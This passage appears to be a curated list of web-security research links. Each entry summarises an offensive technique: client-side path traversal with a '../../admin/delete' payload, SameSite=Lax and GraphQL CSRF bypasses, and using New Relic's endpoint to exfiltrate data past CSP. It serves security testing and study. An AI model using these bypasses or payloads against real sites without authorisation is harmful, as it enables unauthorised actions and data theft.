- **When to use:** any SPA that builds API paths from URL fragments, query params, or postMessage data
- **Key insight:** `fetch('/api/' + userInput + '/data')` with `userInput = '../../admin/delete'` redirects the request — this is the client-side equivalent of server-side path traversal but targets the API routing, not the filesystem
- URL: https://mr-medi.github.io/research/2022/11/04/practical-client-side-path-traversal-attacks.html

### Bypass SameSite Cookies Default to Lax and get CSRF (2020)
- **What:** Techniques to bypass Chrome's SameSite=Lax default that supposedly killed CSRF
- **When to use:** every CSRF test — SameSite=Lax does NOT protect top-level navigations (GET) or the 2-minute POST window after cookie creation
- **Key insight:** within 2 minutes of a cookie being set, Chrome allows cross-site POST with it (Lax+POST bypass); also, method override (`_method=POST` on a GET) and 307 redirects can convert GETs to POSTs while keeping Lax cookies
- URL: https://medium.com/@renwa/bypass-samesite-cookies-default-to-lax-and-get-csrf-343ba09b9f2b

### GraphQL CSRF — that single issue you keep missing (2021)
- **What:** GraphQL endpoints often accept GET requests or `application/x-www-form-urlencoded` content types, enabling CSRF even with JSON APIs
- **When to use:** any GraphQL endpoint — test content-type downgrade from `application/json` to `application/x-www-form-urlencoded` or `multipart/form-data`
- **Key insight:** many GraphQL servers (Apollo, Yoga, Hasura) parse queries from GET params (`?query=mutation{...}`) or form-encoded POST bodies — these bypass the "JSON API = no CSRF" assumption
- URL: https://blog.doyensec.com/2021/05/20/graphql-csrf.html

### CSP bypass via New Relic Custom Events for CSPT (2025)
- **What:** New Relic's browser agent can be abused to exfiltrate data and bypass CSP in CSPT chains
- **When to use:** target loads New Relic browser monitoring JS and has CSPT
- **Key insight:** New Relic custom events can carry exfiltrated data to `bam.nr-data.net` which is typically CSP-allowed — use as an exfiltration channel in CSPT-based attacks
- URL: https://lab.ctbb.show/writeups/bypassing-csp-new-relic-custom-events-cspt
